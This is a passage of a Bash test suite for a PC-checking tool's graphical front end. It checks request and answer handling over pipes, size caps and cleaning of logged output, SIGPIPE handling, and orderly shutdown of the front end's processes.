    [[ $rc -eq 0 && ${#a} -gt 60000 ]] && echo "front-large-answer"
    # A fix being applied: the window's spinner. The scan: its progress window.
    ui_busy_start 'Applying: "Firewall"'; ui_busy_stop
    ui_progress_start "Checking your PC…" 4; ui_progress_set 2 "Firewall"; ui_progress_set 4 "Malware" slow; ui_progress_stop
    ui_theme_prepare() { echo "prepared for ${UI_THEME}" >> "$W/front-theme-prepared"; }
    UI_THEME=light; ui_theme_changed; UI_THEME=system
    ui_theme_prepare() { :; }
    [[ "$(cat "$W/front-theme-prepared" 2>/dev/null)" == "prepared for light" ]] && echo "theme-change-refreshes-the-kdialog-theme"
    a=$(ui_app wizard '{"say":"after"}')
    [[ "$a" == *'"n": 7}' ]] && grep -qxF '{"busy": "Applying: \"Firewall\""}' "$FL" && grep -qxF '{"busy": ""}' "$FL" \
        && [[ -z "$_PROGRESS_FD" && -z "$_PROGRESS_REF" ]] && echo "front-busy-in-window"
    [[ "$(grep -c '"progress"' "$FL")" -eq 6 ]] && grep -qF '"line": "22\t0\tFirewall\t"' "$FL" && grep -qF '"line": "90\t1\tMalware\t' "$FL" \
        && grep -qF '"line": "100\t0\tDone\t"' "$FL" && grep -qxF '{"progress": "stop"}' "$FL" && echo "front-progress-lines"
    grep -qxF '{"theme": "light"}' "$FL" && echo "front-theme-sent"

    # It dies while a page is asked from $(...): 3 there, and the main
    # shell learns it from the file.
    a=$(ui_app wizard '{"die":true}'); rc=$?
    [[ $rc -eq 3 && -z "$a" && "$_QML_OK" == yes ]] && ! _qml_ok && [[ "$_QML_OK" == no && -z "$_UI_FRONT_W" ]] && echo "front-died-falls-back"
    ui_app wizard '{}' > /dev/null; [[ $? -eq 4 ]] && echo "front-not-used-again"
    # With the front end gone, a question is asked with kdialog (whose
    # Enter, exit 0, is the "No" answer of a question that defaults to No).
    _as_desktop_user() { printf '%s\n' "$@" >> "$W/front-kd"; echo "bsa-kdialog-exit:0"; return 0; }
    ! ui_yesno "Continue?" && [[ "$(grep -A1 -x -- --yes-label "$W/front-kd" | tail -n 1)" == No && "$(grep -A1 -x -- --no-label "$W/front-kd" | tail -n 1)" == Yes ]] \
        && [[ ! -e "$RUN_TMP/kdialog-failed" && "$UI_MODE" == kde ]] && echo "front-gone-kdialog-asks"

    new_run; ui_front_start
    a=$(ui_app wizard '{"fail":true}'); rc=$?
    for _ in $(seq 1 100); do grep -qx quit "$FL" && break; sleep 0.1; done
    [[ $rc -eq 3 ]] && grep -qx quit "$FL" && ! _qml_ok && echo "front-page-failure-is-3"
    # A status that is none of "answered", "cancelled" and "failed" is not
    # an answer either.
    new_run; ui_front_start
    a=$(ui_app wizard '{"status":2}'); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && ! _qml_ok && echo "front-unknown-status-is-3"
    # Where the front end cannot run it is not started.
    new_run; _QML_OK=no; ui_front_start
    [[ -z "$_UI_FRONT_W" && -z "$(ls -A "$RUN_TMP")" ]] && ! grep -q '^pid ' "$FL" && echo "front-not-started-where-it-cannot-run"
    new_run; ui_front_start
    a=$(ui_app wizard '{"garbage":true}'); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && echo "front-bad-answer-is-3"
    new_run
    _ui_app_cmd() { return 3; }
    ui_front_start
    a=$(ui_app wizard '{"say":"x"}'); rc=$?
    [[ ( $rc -eq 3 || $rc -eq 4 ) && -z "$a" ]] && ! _qml_ok && echo "front-cannot-start"
    # A page in a window of its own (the front end was not started): every
    # end but "answered" and "cancelled" is 3, and the shell that asked in
    # $(...) knows afterwards that the front end is not to be used.
    new_run
    _ui_app_cmd() { echo '{"not":"an answer"}'; return 2; }
    a=$(ui_app settings '{}'); rc=$?
    [[ $rc -eq 3 && -z "$a" && "$_QML_OK" == yes ]] && ! _qml_ok && echo "front-one-shot-failure-is-3-and-remembered"
    # Its answer has the limit of the long-lived one's, and no more of it
    # is read: 300 MB of "answer" under a memory limit the shell could not
    # hold them in.
    new_run
    _ui_app_cmd() { head -c $(( _UI_FRONT_LINE_MAX - 1 )) /dev/zero | tr '\0' x; echo; }
    a=$(ui_app settings '{}'); rc=$?
    [[ $rc -eq 0 && ${#a} -eq $(( _UI_FRONT_LINE_MAX - 1 )) ]] && _qml_ok && echo "front-one-shot-longest-answer"
    _ui_app_cmd() { head -c 300000000 /dev/zero 2>/dev/null | tr '\0' x 2>/dev/null; }
    a=$(ulimit -v 200000; ui_app settings '{}'); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && ! _qml_ok && echo "front-one-shot-answer-capped"
    # kdialog's answer: read up to the same limit, its status kept.
    (
        RUN_TMP=""; UI_MODE=kde
        set +o pipefail     # the status must not depend on the caller's options
        _as_desktop_user() { head -c 300000000 /dev/zero 2>/dev/null | tr '\0' x 2>/dev/null; }
        n=$(_kd --inputbox x | wc -c)
        _as_desktop_user() { echo picked; return 1; }
        a=$(_kd --menu x); rc=$?
        [[ "$n" -eq "$_UI_FRONT_LINE_MAX" && $rc -eq 1 && "$a" == picked ]] && echo "kdialog-answer-capped-status-kept"
    )
    _ui_app_cmd() { python3 -I "$W/fake-front.py" "$FL" "$@"; }

    # A subshell does not start the front end: it would end with the subshell.
    new_run
    ( ui_front_start; [[ -z "$_UI_FRONT_W" ]] ) && [[ -z "$(ls -A "$RUN_TMP")" ]] && echo "front-not-started-in-a-subshell"
    # A request is one line, whatever is in its input.
    ui_front_start
    a=$(ui_app wizard $'{"say":\n"two lines"}'); rc=$?
    [[ $rc -eq 0 && "$a" == *'"say": "two lines"'* ]] && echo "front-request-is-one-line"
    # "That request could not be read" (an answer without an id) means the
    # front end failed, even if an answer follows.
    a=$(ui_app wizard '{"noid":true,"say":"late"}'); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && ! _qml_ok && echo "front-answer-without-id-is-3"
    # The longest answer line: one byte less than the limit. A longer line
    # is refused even when what is read of it has the form of an answer,
    # and the limit counts bytes whatever the language settings are.
    new_run; ui_front_start
    a=$(ui_app wizard "{\"line\":$(( _UI_FRONT_LINE_MAX - 1 ))}"); rc=$?
    [[ $rc -eq 0 && "$a" == '"xxx'*'x"' ]] && _ui_front_up && echo "front-longest-answer"
    a=$(ui_app wizard "{\"line\":${_UI_FRONT_LINE_MAX},\"more\":50}"); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && ! _qml_ok && echo "front-cut-answer-is-3"
    if grep -qiE '^C\.utf-?8$' < <(locale -a 2>/dev/null); then
        # A whole line of exactly the limit in bytes, and half as many characters.
        new_run; ui_front_start
        a=$(LC_ALL=C.UTF-8; ui_app wizard "{\"line\":${_UI_FRONT_LINE_MAX},\"fill\":\"é\"}"); rc=$?
        [[ $rc -eq 3 && -z "$a" ]] && echo "front-answer-limit-counts-bytes"
    else
        echo "front-answer-limit-counts-bytes (no UTF-8 locale here: not tried)"
    fi

    # The front end ends between two requests, when nobody waits for an
    # answer: the helper's file says so. From then on nothing is sent to
    # it, and the scan's progress is a kdialog bar.
    new_run; ui_front_start
    a=$(ui_app wizard '{"say":"x"}')
    _ui_front_send '{"leave":true}'
    for _ in $(seq 1 50); do [[ -e "$RUN_TMP/ui-front-gone" ]] && break; sleep 0.1; done
    [[ -e "$RUN_TMP/ui-front-gone" && -n "$_UI_FRONT_W" ]] && _proc_stat "$_UI_FRONT_PID" && echo "front-gone-between-requests-is-noted"
    ! _ui_front_up && ! _ui_front_send '{"busy":"x"}' && echo "front-gone-nothing-sent"
    ui_progress_start "Checking" 3
    [[ "$_PROGRESS_BACKEND" == kdialog && -z "$_UI_FRONT_W" ]] && echo "front-gone-progress-is-kdialog"
    ui_progress_stop

    # A write to a pipe that nobody reads fails: it does not end the shell
    # (SIGPIPE), which would skip the EXIT trap. Afterwards the signal is
    # as it was before, for this shell and for the programs started from
    # here: at its default, unless it was ignored when the suite started.
    sigign() { bash -c 'awk "/^SigIgn:/ { print \$2 }" "/proc/$$/status"'; }
    ign0=$(sigign)
    mkfifo "$W/dead-pipe"
    cat "$W/dead-pipe" > /dev/null & rdr=$!
    exec {dw}> "$W/dead-pipe"
    kill "$rdr"; wait "$rdr" 2>/dev/null
    ( _pipe_write "$dw" "x"; echo "pipe-write-status-$?" ); echo "pipe-write-shell-status-$?"
    ( _pipe_write "$dw" "x"; echo x >&"$dw"; echo "pipe-write-shell-went-on" ) > "$W/pipe-after" 2>/dev/null; prc=$?
    if (( SIGPIPE_IGNORED )); then
        [[ $prc -eq 0 ]] && grep -qx pipe-write-shell-went-on "$W/pipe-after" && pipe_after=same
    else
        [[ $prc -eq 141 && ! -s "$W/pipe-after" ]] && pipe_after=same
    fi
    [[ "${pipe_after:-}" == same && -n "$ign0" && "$(sigign)" == "$ign0" ]] && echo "pipe-write-leaves-sigpipe-alone"
    exec {dw}>&-
    # The same write to a pipe that is full, with a reader that takes
    # nothing out of it: given up after a moment, and nothing left behind.
    mkfifo "$W/full-pipe"
    exec {dr}<> "$W/full-pipe" {dw}> "$W/full-pipe"
    timeout 2 head -c 200000 /dev/zero >&"$dw"; filled=$?
    # (In a shell of its own, which is ended should it wait for ever.
    # Processes are counted without the ones that have ended and wait to
    # be collected, which "pgrep" and "kill -0" still find.)
    procs_running() { local p n=0; for p in $(pgrep -x "$1"); do _proc_stat "$p" && n=$((n + 1)); done; echo "$n"; }
    nb=$(procs_running bash); rm -f "$W/soon-status"
    ( _pipe_write_soon "$dw" '{"quit":true}'; echo "$?" > "$W/soon-status" ) & soon=$!
    for _ in $(seq 1 300); do [[ -s "$W/soon-status" ]] && break; sleep 0.1; done
    [[ -s "$W/soon-status" ]] || pkill -KILL -P "$soon"
    kill -KILL "$soon" 2>/dev/null; wait "$soon" 2>/dev/null
    for _ in $(seq 1 50); do [[ "$(procs_running bash)" -le "$nb" ]] && break; sleep 0.1; done
    [[ $filled -eq 124 && "$(cat "$W/soon-status" 2>/dev/null)" == 1 && "$(procs_running bash)" -le "$nb" ]] && echo "pipe-write-soon-gives-up-on-a-full-pipe"
    exec {dw}>&- {dr}<&-
    # ... and to a pipe that is read: the line arrives.
    mkfifo "$W/read-pipe"
    cat "$W/read-pipe" > "$W/read-pipe.out" & rdr=$!
    exec {dw}> "$W/read-pipe"
    _pipe_write_soon "$dw" "a line"; src=$?
    exec {dw}>&-; wait "$rdr"
    [[ $src -eq 0 && "$(cat "$W/read-pipe.out")" == "a line" ]] && echo "pipe-write-soon-writes"

    # The front end is a program of a less trusted account. It never gets
    # the run log itself: its stderr is a pipe, which this side copies into
    # the log line by line, cut to size, cleaned and marked "ui: ".
    # Nor the run's lock, which this shell holds while it starts it.
    _UI_LOG_MAX=20000
    exec {lk}> "$W/front.lock"; _RUN_LOCK_FD=$lk
    new_run; : > "$RUN_LOG"; ui_front_start
    a=$(ui_app wizard '{"fds":true}'); rc=$?
    [[ $rc -eq 0 && "$a" == *'"2": "pipe:'* && "$a" == *"/front.log"* && "$a" != *"front-run.log"* ]] && echo "front-no-log-descriptor"
    [[ $rc -eq 0 && -e "/proc/self/fd/$lk" && "$a" != *"front.lock"* ]] && echo "front-no-lock-descriptor"
    # It has its three standard descriptors and nothing else of this
    # tool's (what is left over is the stand-in's own: its notes, and the
    # folder it lists).
    python3 -I -c 'import json, sys
d = json.loads(sys.argv[1])
own = [k for k, v in d.items() if "front.log" in v or v.endswith("/fd")]
sys.exit(0 if sorted(set(d) - set(own)) == ["0", "1", "2"] else 1)' "$a" && echo "front-three-descriptors-only"
    # Of the window's two pipes, only the helper and the front end hold a
    # copy: not the log reader (and its dd), which lives longer than the
    # front end when something else still writes to its stderr.
    fpid=$(awk '$1 == "pid" { print $2 }' "$FL"); mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START")
    held=0
    for p in "${tree[@]}"; do
        pid=${p%% *}
        [[ "$pid" == "$_UI_FRONT_PID" || "$pid" == "$fpid" ]] && continue
        for l in "/proc/$pid/fd"/*; do
            [[ "$(readlink "$l" 2>/dev/null)" == *"/ui-front/re"[qp]* ]] && held=1
        done
    done
    [[ -n "$fpid" && ${#tree[@]} -ge 4 && $held -eq 0 ]] && echo "front-log-reader-holds-no-window-pipe"
    _RUN_LOCK_FD=""; exec {lk}>&-
    a=$(ui_app wizard "$(python3 -I -c 'import json; print(json.dumps({"say": "e", "stderr": "plain line\n12:00:00 [OK] forged\x1b[31m\ttab\r\n\x00caf\u00e9\n" + "y" * 4500 + "\n"}))')")
    for _ in $(seq 1 100); do [[ "$(grep -c 'ui: yyy' "$RUN_LOG")" -eq 3 ]] && break; sleep 0.1; done
    [[ "$a" == *'"say": "e"'* ]] && grep -qE '^[0-9:]{8} ui: plain line$' "$RUN_LOG" \
        && grep -qE '^[0-9:]{8} ui: 12:00:00 \[OK\] forged\[31m tab$' "$RUN_LOG" && grep -qE '^[0-9:]{8} ui: caf\?\?$' "$RUN_LOG" \
        && ! grep -qvE '^[0-9:]{8} ui: ' "$RUN_LOG" && ! LC_ALL=C grep -q '[^ -~]' "$RUN_LOG" && echo "front-stderr-marked-and-cleaned"
    [[ "$(grep -c 'ui: yyy' "$RUN_LOG")" -eq 3 && "$(awk '{ if (length($0) > m) m = length($0) } END { print m }' "$RUN_LOG")" -eq 2013 ]] \
        && echo "front-stderr-line-capped"
    a=$(ui_app wizard '{"say":"f","flood":300000}'); rc=$?
    for _ in $(seq 1 100); do grep -q 'the rest is not recorded' "$RUN_LOG" && break; sleep 0.1; done
    sleep 0.3
    b=$(ui_app wizard '{"say":"g","stderr":"after the cap\n"}')
    [[ $rc -eq 0 && "$a" == *'"say": "f"'* && "$b" == *'"say": "g"'* && "$(stat -c %s "$RUN_LOG")" -lt 30000 ]] \
        && grep -q 'ui: (the window wrote more than 20000 bytes' "$RUN_LOG" && ! grep -q 'after the cap' "$RUN_LOG" && echo "front-stderr-total-capped"

    # NUL bytes are counted too ("read" drops them unseen): a front end
    # that writes nothing else is cut off at the same limit, and the reader
    # ends instead of reading for the rest of the run.
    : > "$RUN_LOG"; t0=$SECONDS
    timeout 30 cat /dev/zero | _ui_log_reader "$W/no-such-stop-file"; st=("${PIPESTATUS[@]}")
    # (The writer ends when the reader has closed the pipe, long before
    # its 60 seconds are over; how it ends: see PIPE_END.)
    timeout 60 cat /dev/zero 2>/dev/null | _ui_log_reader "$W/no-such-stop-file"; st=("${PIPESTATUS[@]}")
    [[ ${st[0]} -eq $PIPE_END && ${st[1]} -eq 0 && $(( SECONDS - t0 )) -lt 30 && ! -s "$RUN_LOG" ]] && echo "front-stderr-nul-bytes-capped"
    t0=$SECONDS
    timeout 60 bash -c 'while :; do head -c 5000 /dev/zero || exit; echo || exit; done' 2>/dev/null | _ui_log_reader "$W/no-such-stop-file"; st=("${PIPESTATUS[@]}")
    [[ ${st[0]} -eq $PIPE_END && $(( SECONDS - t0 )) -lt 30 && "$(stat -c %s "$RUN_LOG")" -lt 1000 ]] && echo "front-stderr-nul-lines-capped"
    # What it logs is not held back, and a program that keeps the pipe
    # open does not keep the reader (or its dd) once the stop file is there.
    dd_running() { procs_running dd; }
    # The writer goes on (to the stop file, then to holding the pipe) only
    # when this side has seen its first line in the log.
    : > "$RUN_LOG"; rm -f "$W/reader-stop" "$W/reader-go"; ndd=$(dd_running)
    ( echo "first line"; until [[ -e "$W/reader-go" ]]; do sleep 0.1; done; : > "$W/reader-stop"; exec sleep 21 ) \
        {_UI_FRONT_W}>&- {_UI_FRONT_R}<&- | _ui_log_reader "$W/reader-stop" &
    rd=$!
    for _ in $(seq 1 200); do grep -q 'ui: first line' "$RUN_LOG" && break; sleep 0.1; done
    grep -q 'ui: first line' "$RUN_LOG" && [[ ! -e "$W/reader-stop" ]] && echo "front-stderr-logged-at-once"
    : > "$W/reader-go"
    for _ in $(seq 1 200); do _proc_stat "$rd" || break; sleep 0.1; done
    for _ in $(seq 1 50); do [[ "$(dd_running)" == "$ndd" ]] && break; sleep 0.1; done
    [[ -e "$W/reader-stop" ]] && ! _proc_stat "$rd" && [[ "$(dd_running)" == "$ndd" ]] && echo "front-stderr-reader-ends-on-stop-file"
    pkill -x -f 'sleep 21'
    # Nor does a program that keeps writing keep it: the stop file is seen
    # while the lines keep coming, too.
    : > "$RUN_LOG"; rm -f "$W/chatty-stop"
    ( while echo chatter; do sleep 0.2; done ) {_UI_FRONT_W}>&- {_UI_FRONT_R}<&- 2>/dev/null | _ui_log_reader "$W/chatty-stop" &
    rd=$!
    for _ in $(seq 1 200); do grep -q 'ui: chatter' "$RUN_LOG" && break; sleep 0.1; done
    : > "$W/chatty-stop"
    for _ in $(seq 1 200); do _proc_stat "$rd" || break; sleep 0.1; done
    for _ in $(seq 1 50); do [[ "$(dd_running)" == "$ndd" ]] && break; sleep 0.1; done
    grep -q 'ui: chatter' "$RUN_LOG" && ! _proc_stat "$rd" && [[ "$(dd_running)" == "$ndd" ]] && echo "front-stderr-reader-ends-while-lines-keep-coming"
    builtin kill "$rd" 2>/dev/null; wait 2>/dev/null

    # A program started through _no_tty (a fix, another account's program)
    # does not get the window's two pipes; any other child does. Its exit
    # status comes through.
    probe='for f in "$@"; do [[ -e /proc/self/fd/$f ]] && printf "has-%s " "$f"; done; exit 7'
    plain=$(bash -c "$probe" _ "$_UI_FRONT_W" "$_UI_FRONT_R"); prc=$?
    quiet=$(_no_tty bash -c "$probe" _ "$_UI_FRONT_W" "$_UI_FRONT_R"); qrc=$?
    [[ -n "$_UI_FRONT_W" && "$plain" == "has-${_UI_FRONT_W} has-${_UI_FRONT_R} " && -z "$quiet" && $prc -eq 7 && $qrc -eq 7 ]] \
        && echo "no-tty-drops-window-pipes"
    # The same for a program started "as another account" that is this one.
    same=$(_as_user root bash -c "$probe" _ "$_UI_FRONT_W" "$_UI_FRONT_R"); src=$?
    [[ -n "$_UI_FRONT_W" && -z "$same" && $src -eq 7 ]] && echo "same-account-drops-window-pipes"

    # ui_front_stop ends the front end's processes (the helper subshell,
    # the front end, the log reader) and nothing else - also a front end
    # that is stuck.
    # Every signal this shell sends from here on is noted, with what the
    # target was at that moment: its start time and its account.
    kill() {
        local t="${!#}" sig="${1#-}"
        [[ "$1" == -s ]] && sig=$2
        if _proc_stat "$t"; then echo "$t $_PS_START $(stat -c %u "/proc/$t" 2>/dev/null) $sig"; else echo "$t gone - $sig"; fi >> "$W/front-kills"
        builtin kill "$@"
    }
    # kills_in_tree — every signal noted went to a process of the list.
    kills_in_tree() {
        local kp ks _ p
        while read -r kp ks _; do
            for p in "${tree[@]}"; do [[ "$p" == "$kp $ks "* ]] && continue 2; done
            return 1
        done < "$W/front-kills"
        return 0
    }
    fpid=$(awk '$1 == "pid" { print $2 }' "$FL"); mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START")
    builtin kill -0 "$_UI_FRONT_PID" && [[ -n "$_UI_FRONT_START" && "${tree[0]}" == "$_UI_FRONT_PID $_UI_FRONT_START own" ]] \
        && [[ -z "$(_proc_tree "$_UI_FRONT_PID" "1$_UI_FRONT_START")" ]] && echo "front-helper-named-by-id-and-start-time"
    sleep 300 {_UI_FRONT_W}>&- {_UI_FRONT_R}<&- & other=$!
    : > "$W/front-kills"
    ui_front_stop
    # A front end that leaves when told is not signalled at all.
    [[ ! -s "$W/front-kills" && -z "$_UI_FRONT_PID" && -z "$_UI_FRONT_START" ]] && echo "front-stop-sends-no-signal"
    # An id that another process has taken over (the start time differs) is
    # never signalled, whatever the list says about it.
    _proc_stat "$other"; ostart=$_PS_START
    _kill_same KILL "$other" "1$ostart"
    _ui_front_signal KILL "$other 1$ostart own" "$other 1$ostart user" "$other $ostart other"
    _ui_front_reap "$other 1$ostart own"
    builtin kill -0 "$other" 2>/dev/null && [[ ! -s "$W/front-kills" ]] && echo "front-stop-spares-a-reused-id"
    [[ -n "$fpid" && ${#tree[@]} -ge 2 && " ${tree[*]%% *} " == *" $fpid "* && -z "$(_procs_left "${tree[@]}")" ]] \
        && ! kill -0 "$fpid" 2>/dev/null && kill -0 "$other" 2>/dev/null && echo "front-processes-gone-after-stop"
    # A child of this shell that still holds the two pipes keeps the helper
    # waiting: only the helper is signalled then, and without a long wait.
    # (The wait is counted in looks, 0.02 seconds apart, not in seconds: a
    # busy machine makes each look slower, not more of them. The full wait
    # for a front end that does not leave is 100 looks.)
    new_run; ui_front_start
    a=$(ui_app wizard '{"say":"x"}')
    mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START"); hpid=$_UI_FRONT_PID
    command sleep 300 & holder=$!
    : > "$W/front-kills"; looks=0
    sleep() { looks=$(( looks + 1 )); command sleep "$@"; }
    ui_front_stop
    unset -f sleep
    [[ "$(cut -d' ' -f1 "$W/front-kills" | sort -u)" == "$hpid" && $looks -ge 10 && $looks -lt 60 && -z "$(_procs_left "${tree[@]}")" ]] \
        && kills_in_tree && builtin kill -0 "$holder" 2>/dev/null && echo "front-stop-with-a-pipe-holder"
    builtin kill "$holder" 2>/dev/null
    new_run; ui_front_start; _ui_front_send '{"hang":true}'
    for _ in $(seq 1 100); do grep -qx hanging "$FL" && break; sleep 0.1; done
    fpid=$(awk '$1 == "pid" { print $2 }' "$FL"); mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START")
    : > "$W/front-kills"; t0=$SECONDS
    ui_front_stop
    grep -qx hanging "$FL" && [[ -n "$fpid" && ${#tree[@]} -ge 3 && -z "$(_procs_left "${tree[@]}")" ]] && ! _proc_stat "$fpid" \
        && builtin kill -0 "$other" 2>/dev/null && [[ $(( SECONDS - t0 )) -le 20 ]] && echo "front-stuck-process-ended"
    [[ -s "$W/front-kills" ]] && kills_in_tree && echo "front-stuck-signals-only-its-processes"
    # It is asked to end (TERM) before it is ended (KILL) ...
    [[ "$(awk -v p="$fpid" '$1 == p { print $4 }' "$W/front-kills" | uniq | tr '\n' ' ')" == "TERM KILL " ]] && echo "front-stuck-term-before-kill"
    # ... and one that ends when asked is not sent KILL at all. (It has a
    # moment to end in, which a busy machine may not give it: one try of
    # three must show that; a tool that always sends KILL fails them all.)
    for _ in 1 2 3; do
        new_run; ui_front_start; _ui_front_send '{"deaf":true}'
        for _ in $(seq 1 100); do grep -qx deaf "$FL" && break; sleep 0.1; done
        fpid=$(awk '$1 == "pid" { print $2 }' "$FL"); mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START")
        : > "$W/front-kills"
        ui_front_stop
        grep -qx deaf "$FL" && [[ -n "$fpid" ]] && ! _proc_stat "$fpid" && [[ -z "$(_procs_left "${tree[@]}")" ]] && kills_in_tree \
            && grep -q "^$fpid .* TERM\$" "$W/front-kills" && ! grep -q ' KILL$' "$W/front-kills" \
            && echo "front-that-ends-on-term-gets-no-kill" && break
    done
    # The same when the helper has ended before it (ended from outside):
    # there is no process to find the front end from, so what was seen
    # below the helper while it lived is what is ended.
    new_run; ui_front_start; _ui_front_send '{"hang":true}'
    for _ in $(seq 1 100); do grep -qx hanging "$FL" && break; sleep 0.1; done
    fpid=$(awk '$1 == "pid" { print $2 }' "$FL"); _ui_front_up; mapfile -t tree < <(_proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START"); hpid=$_UI_FRONT_PID
    builtin kill -KILL "$hpid"
    for _ in $(seq 1 100); do _proc_stat "$hpid" || break; sleep 0.1; done
    orphan=no; ! _proc_stat "$hpid" && _proc_stat "$fpid" && [[ " $(_ui_front_seen | tr '\n' ' ')" == *" $fpid $_PS_START own "* ]] && orphan=yes
    : > "$W/front-kills"; t0=$SECONDS
    ui_front_stop
    [[ "$orphan" == yes && -s "$W/front-kills" && $(( SECONDS - t0 )) -le 20 ]] && ! _proc_stat "$fpid" && kills_in_tree \
        && builtin kill -0 "$other" 2>/dev/null && echo "front-stuck-without-its-helper-ended"
    builtin kill -KILL "$fpid" 2>/dev/null
    builtin kill "$other" 2>/dev/null
    unset -f kill
    _UI_LOG_MAX=262144

    # An answer that never ends (no line end within the limit) is a failed
    # front end, not memory without end.
    new_run; ui_front_start
    a=$(ui_app wizard '{"long":1200000}'); rc=$?
    [[ $rc -eq 3 && -z "$a" ]] && ! _qml_ok && echo "front-endless-answer-is-3"

    # The tool's exit: quit is sent, nothing is left running.
    new_run; ui_front_start
    a=$(ui_app wizard '{"say":"x"}'); pid="$_UI_FRONT_PID"
    _cleanup
    for _ in $(seq 1 100); do grep -qx quit "$FL" && ! kill -0 "$pid" 2>/dev/null && break; sleep 0.1; done
    grep -qx quit "$FL" && ! kill -0 "$pid" 2>/dev/null && [[ -z "$_UI_FRONT_W" && ! -d "$RUN_TMP" ]] && echo "front-stopped-on-exit"

    # Not running (no private folder for the pipes): one page, one window.
    UI_MODE=kde; _QML_OK=yes; RUN_TMP=""; : > "$FL"
    ui_app wizard '{"say":"x"}' > "$W/front-a9"; rc=$?
    [[ $rc -eq 0 && "$(cat "$W/front-a9")" == '{"oneshot": "wizard"}' && -z "$_UI_FRONT_W" ]] && echo "front-one-shot-without-folder"
    # ... and the scan's progress in a window of its own ("app.py progress").
    : > "$FL"
    ui_progress_start "Checking" 3; pb=$_PROGRESS_BACKEND; pfd=$_PROGRESS_FD
    ui_progress_set 1 "Firewall"; ui_progress_stop
    for _ in $(seq 1 100); do grep -qx 'oneshot progress' "$FL" && break; sleep 0.1; done
    [[ "$pb" == window && -n "$pfd" && -z "$_PROGRESS_FD" && -z "$_UI_FRONT_W" ]] && grep -qx 'oneshot progress' "$FL" && echo "progress-in-a-window-of-its-own"
) > "$W/front.out" 2>&1
for m in front-started front-answer-in-subshell front-one-process front-cancelled-is-1 front-stale-answer-skipped front-large-answer \
         front-busy-in-window front-progress-lines front-theme-sent front-died-falls-back front-not-used-again front-gone-kdialog-asks \
         front-page-failure-is-3 front-bad-answer-is-3 front-cannot-start front-stopped-on-exit front-one-shot-without-folder \
         front-no-log-descriptor front-stderr-marked-and-cleaned front-stderr-line-capped front-stderr-total-capped \
         front-stderr-nul-bytes-capped front-stderr-nul-lines-capped front-stderr-logged-at-once front-stderr-reader-ends-on-stop-file \
         no-tty-drops-window-pipes front-helper-named-by-id-and-start-time front-processes-gone-after-stop front-stop-sends-no-signal \
         front-stop-spares-a-reused-id front-stop-with-a-pipe-holder front-stuck-process-ended front-stuck-signals-only-its-processes front-endless-answer-is-3 \
         front-one-shot-failure-is-3-and-remembered front-not-started-in-a-subshell front-request-is-one-line front-answer-without-id-is-3 \
         front-longest-answer front-cut-answer-is-3 front-answer-limit-counts-bytes front-gone-between-requests-is-noted front-gone-nothing-sent \
         front-gone-progress-is-kdialog pipe-write-status-1 pipe-write-shell-status-0 pipe-write-leaves-sigpipe-alone front-no-lock-descriptor \
         same-account-drops-window-pipes front-stuck-without-its-helper-ended \
         front-unknown-status-is-3 front-not-started-where-it-cannot-run front-one-shot-longest-answer front-one-shot-answer-capped \
         kdialog-answer-capped-status-kept theme-change-refreshes-the-kdialog-theme pipe-write-soon-gives-up-on-a-full-pipe \
         pipe-write-soon-writes front-three-descriptors-only front-stderr-reader-ends-while-lines-keep-coming \
         front-log-reader-holds-no-window-pipe front-stuck-term-before-kill front-that-ends-on-term-gets-no-kill \
         progress-in-a-window-of-its-own; do
    expect "$W/front.out" "$m" "$m"
done

# A signal that goes to every process of the tool while a fix is being
# recorded (the session ends, the terminal is closed): the main shell holds
# it back, the window's helper and the front end are ended by it. The next
# line for the window then has no reader. The tool must not be ended by
# that write (SIGPIPE: no EXIT trap, nothing cleaned up): it goes on
# without the window, and stops in order when the fix is recorded.
cat > "$W/sigpipe.sh" <<'SIGEOF'
# shellcheck disable=SC1090
source "$TOOL"
RUN_LOG="$W/sigpipe-run.log"; : > "$RUN_LOG"; RUN_TMP=$(mktemp -d "$W/sigpipe-rt.XXXXXX")
_ui_app_cmd() { python3 -I "$W/fake-front.py" "$W/sigpipe-front.log" "$@"; }
UI_MODE=kde; _QML_OK=yes
trap _on_signal INT TERM HUP
trap 'echo "exit-trap-ran"; _cleanup' EXIT
ui_front_start
a=$(ui_app wizard '{"say":"x"}'); echo "first-page-status-$?"
_signals_hold
ui_busy_start "Applying a fix"
kill -TERM 0
for _ in $(seq 1 50); do _proc_stat "$_UI_FRONT_PID" || break; sleep 0.1; done
_proc_stat "$_UI_FRONT_PID" || echo "helper-ended"
ui_busy_stop
[[ -e "$RUN_TMP/ui-front-gone" ]] && echo "window-marked-gone"
a=$(ui_app confirm '{"say":"y"}'); echo "next-page-status-$?"
echo "fix-recorded"
_signals_release
echo "not reached: the signal takes effect at the release"
SIGEOF
env TOOL="$TOOL" W="$W" setsid --wait bash "$W/sigpipe.sh" > "$W/sigpipe.out" 2>&1
rc=$?
[[ $rc -eq 130 ]] && ok "a signal to every process of the tool: it stops in order (130)" || bad "after a signal to every process of the tool: exit $rc"
for m in first-page-status-0 helper-ended window-marked-gone next-page-status-4 fix-recorded exit-trap-ran; do
    expect "$W/sigpipe.out" "$m" "no window after its helper ended: $m"
done
reject "$W/sigpipe.out" "not reached" "the held signal takes effect when the fix is recorded"
[[ -z "$(compgen -G "$W/sigpipe-rt.*")" ]] && ok "the private folder is removed after that" || bad "private folder left behind: $(compgen -G "$W/sigpipe-rt.*")"

# A front end is a program of a less trusted account, and it can end badly
# in more ways than "it is gone": it leaves a program behind that holds one
# of its pipes, it is stopped with the request pipe full, it hangs on the
# first page. In none of them may this side wait for ever, and the tool's
# exit must always get to its end: the private folder removed, the run's
# lock released, nothing of the tool's left running. Each case is a run of
# its own, in a session of its own, with the lock and the exit trap of a
# real run.
cat > "$W/front-end.sh" <<'FEEOF'
# shellcheck disable=SC1090
source "$TOOL"
echo "$$" > "$W/fe-$1.sid"
STATE_DIR="$W/fe-$1.state"; RUN_ID="fe"; TMPDIR="$W/fe-$1.tmp"; export TMPDIR
mkdir -p "$STATE_DIR" "$TMPDIR"
